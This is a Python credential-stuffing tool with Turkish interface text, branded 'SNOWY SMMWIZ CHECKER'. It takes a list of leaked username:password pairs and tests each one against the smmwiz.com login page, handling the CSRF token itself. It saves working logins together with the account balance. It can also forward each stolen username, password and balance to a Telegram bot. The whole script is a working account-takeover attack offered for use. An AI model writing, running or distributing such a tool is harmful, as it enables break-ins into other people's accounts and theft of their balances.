#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import os
import sys
import time
import re
import requests
from datetime import datetime

ACCENT = '\033[96m'
BOLD = '\033[1m'
WHITE = '\033[97m'
YELLOW = '\033[93m'
GREEN = '\033[92m'
RED = '\033[91m'
BLUE = '\033[94m'
CYAN = '\033[96m'
RESET = '\033[0m'

BOT_TOKEN = ""
CHAT_ID = ""

def clear():
    os.system('clear')

def banner():
    clear()
    print(f"""
{ACCENT}{BOLD}
    ███████╗███╗   ██╗ ██████╗ ██╗    ██╗██╗   ██╗
    ██╔════╝████╗  ██║██╔═══██╗██║    ██║╚██╗ ██╔╝
    ███████╗██╔██╗ ██║██║   ██║██║ █╗ ██║ ╚████╔╝ 
    ╚════██║██║╚██╗██║██║   ██║██║███╗██║  ╚██╔╝  
    ███████║██║ ╚████║╚██████╔╝╚███╔███╔╝   ██║   
    ╚══════╝╚═╝  ╚═══╝ ╚═════╝  ╚══╝╚══╝    ╚═╝   
                                                    
{WHITE}              SNOWY SMMWIZ CHECKER
{YELLOW}           Telegram: @SnowyHQ
{YELLOW}           Kanal: @SnowyTools 
{RESET}""")

def telegram_mesaj(mesaj):
    global BOT_TOKEN, CHAT_ID
    if BOT_TOKEN and CHAT_ID:
        try:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
            requests.post(url, json={"chat_id": CHAT_ID, "text": mesaj, "parse_mode": "HTML"}, timeout=10)
        except:
            pass

def smmwiz_check(username, password):
    session = requests.Session()
    url = "https://smmwiz.com/"
    headers = {
        'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 Chrome/146.0.0.0 Mobile Safari/537.36',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Origin': 'https://smmwiz.com',
        'Referer': 'https://smmwiz.com/'
    }
    try:
        session.headers.update(headers)
        res = session.get(url, timeout=30)
        
        csrf_match = re.search(r'name="(_csrf|_token)"\s+value="([^"]+)"', res.text)
        if not csrf_match:
            return "FAIL", "CSRF Token bulunamadi"
        
        csrf = csrf_match.group(2)
        payload = {"LoginForm[username]": username, "LoginForm[password]": password, "_csrf": csrf}
        pus = session.post(url, data=payload, timeout=30, allow_redirects=True)
        
        if "_identity" in str(session.cookies.get_dict()) or "logout" in pus.text.lower():
            bakiye_match = re.search(r'class="balance-dropdown__name.*?>(.*?)</div>', pus.text)
            bakiye = bakiye_match.group(1).strip() if bakiye_match else None
            if not bakiye:
                bakiye_match2 = re.search(r'\$([\d\.,]{1,10})', pus.text)
                if bakiye_match2:
                    bakiye = f"${bakiye_match2.group(1).strip().replace(',', '')}"
                else:
                    bakiye = "$0.00"
            return "HIT", bakiye
        else:
            return "FAIL", None
    except Exception:
        return "FAIL", None

def main():
    global BOT_TOKEN, CHAT_ID
    
    banner()
    
    print(f"""
{WHITE}══════════════════════════════════════════════════════{RESET}
{WHITE}   🎯 SNOWY SMMWIZ CHECKER{RESET}
{WHITE}   ⚡ SMMWIZ HESAP DOĞRULAMA ARACI{RESET}
{WHITE}   📡 TELEGRAM BİLDİRİM DESTEĞİ{RESET}
{WHITE}══════════════════════════════════════════════════════{RESET}
""")
    
    print(f"\n{YELLOW}[?] Telegram Bot Token girin (boş bırakırsanız bildirimler kapanır){RESET}")
    BOT_TOKEN = input(f"{CYAN}>>> {RESET}").strip()
    
    if BOT_TOKEN:
        print(f"{YELLOW}[?] Telegram Chat ID girin (ZORUNLU){RESET}")
        CHAT_ID = input(f"{CYAN}>>> {RESET}").strip()
        
        if not CHAT_ID:
            print(f"{RED}[!] Bot token girdiniz ama Chat ID girmediniz!{RESET}")
            print(f"{RED}[!] Telegram bildirimleri kapatılıyor...{RESET}")
            BOT_TOKEN = ""
            time.sleep(2)
        else:
            print(f"{GREEN}[+] Telegram bildirimleri aktif!{RESET}")
    else:
        print(f"{YELLOW}[!] Telegram bildirimleri kapatıldı.{RESET}")
    
    print(f"\n{YELLOW}[?] Combo dosyası girin (kullanici:sifre formatında){RESET}")
    print(f"{YELLOW}[?] Çıkmak için 'q' yazın{RESET}\n")
    
    dosya = input(f"{CYAN}>>> {RESET}").strip()
    
    if dosya.lower() == 'q':
        print(f"\n{GREEN}[+] Snowy Smmwiz Checker kapatıldı!{RESET}")
        sys.exit(0)
    
    if not os.path.exists(dosya):
        print(f"{RED}[!] Dosya bulunamadı!{RESET}")
        input(f"\n{YELLOW}[Enter] çıkmak için...{RESET}")
        return
    
    with open(dosya, 'r', encoding='utf-8', errors='ignore') as f:
        combos = [line.strip() for line in f if line.strip() and ':' in line]
    
    if not combos:
        print(f"{RED}[!] Geçerli combo bulunamadı!{RESET}")
        input(f"\n{YELLOW}[Enter] çıkmak için...{RESET}")
        return
    
    with open("@SnowyTools - SMMWIZ HITS.txt", "w", encoding="utf-8") as f:
        f.write(f"SNOWY SMMWIZ CHECKER - HIT LISTESI\n")
        f.write(f"Tarih: {datetime.now().strftime('%d.%m.%Y %H:%M:%S')}\n")
        f.write("="*60 + "\n\n")
    
    print(f"\n{GREEN}[+] Tarama başladı: {len(combos)} hesap taranıyor...{RESET}\n")
    
    hits = []
    bads = []
    total = len(combos)
    start = time.time()
    
    for i, combo in enumerate(combos, 1):
        if ':' not in combo:
            bads.append(combo)
            continue
        
        username, password = combo.split(':', 1)
        username = username.strip()
        password = password.strip()
        
        print(f"{YELLOW}[{i}/{total}]{RESET} {username}:{password}", end=" ")
        
        status, info = smmwiz_check(username, password)
        
        if status == "HIT":
            print(f"{GREEN}✅ HIT! Bakiye: {info}{RESET}")
            hits.append(f"{combo} | Bakiye: {info}")
            
            with open("@SnowyTools - SMMWIZ HITS.txt", "a", encoding="utf-8") as f:
                f.write(f"[HIT] {combo} | Bakiye: {info}\n")
            
            if BOT_TOKEN and CHAT_ID:
                telegram_mesaj(f"✅ <b>SMMWIZ HIT!</b>\n━━━━━━━━━━━━━━━━━━━━━━\n👤 {username}\n🔑 {password}\n💰 {info}\n━━━━━━━━━━━━━━━━━━━━━━\n👑 @SnowyHQ | 📢 @SnowyTools")
        else:
            print(f"{RED}❌ BAD{RESET}")
            bads.append(combo)
        
        time.sleep(0.5)
    
    elapsed = time.time() - start
    
    print(f"\n{CYAN}══════════════════════════════════════════════════════{RESET}")
    print(f"{WHITE}{BOLD}   📊 SONUÇ ÖZETİ{RESET}")
    print(f"{CYAN}══════════════════════════════════════════════════════{RESET}")
    print(f"{GREEN}   ✅ HIT: {len(hits)}{RESET}")
    print(f"{RED}   ❌ BAD: {len(bads)}{RESET}")
    print(f"{BLUE}   📊 TOPLAM: {len(combos)}{RESET}")
    print(f"{BLUE}   ⏱️ SÜRE: {elapsed:.2f} saniye{RESET}")
    print(f"{CYAN}══════════════════════════════════════════════════════{RESET}")
    
    if hits:
        print(f"{GREEN}[+] HIT'ler '@SnowyTools - SMMWIZ HITS.txt' dosyasına kaydedildi!{RESET}")
    
    print(f"\n{RED}{BOLD}   ❄️ SNOWY | DEXRY | WEXRY{RESET}")
    print(f"{CYAN}   📱 Telegram: @SnowyHQ | Kanal: @SnowyTools{RESET}")
    print()
    input(f"{YELLOW}[Enter] çıkmak için...{RESET}")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{YELLOW}[!] Durduruldu!{RESET}")
        sys.exit(0)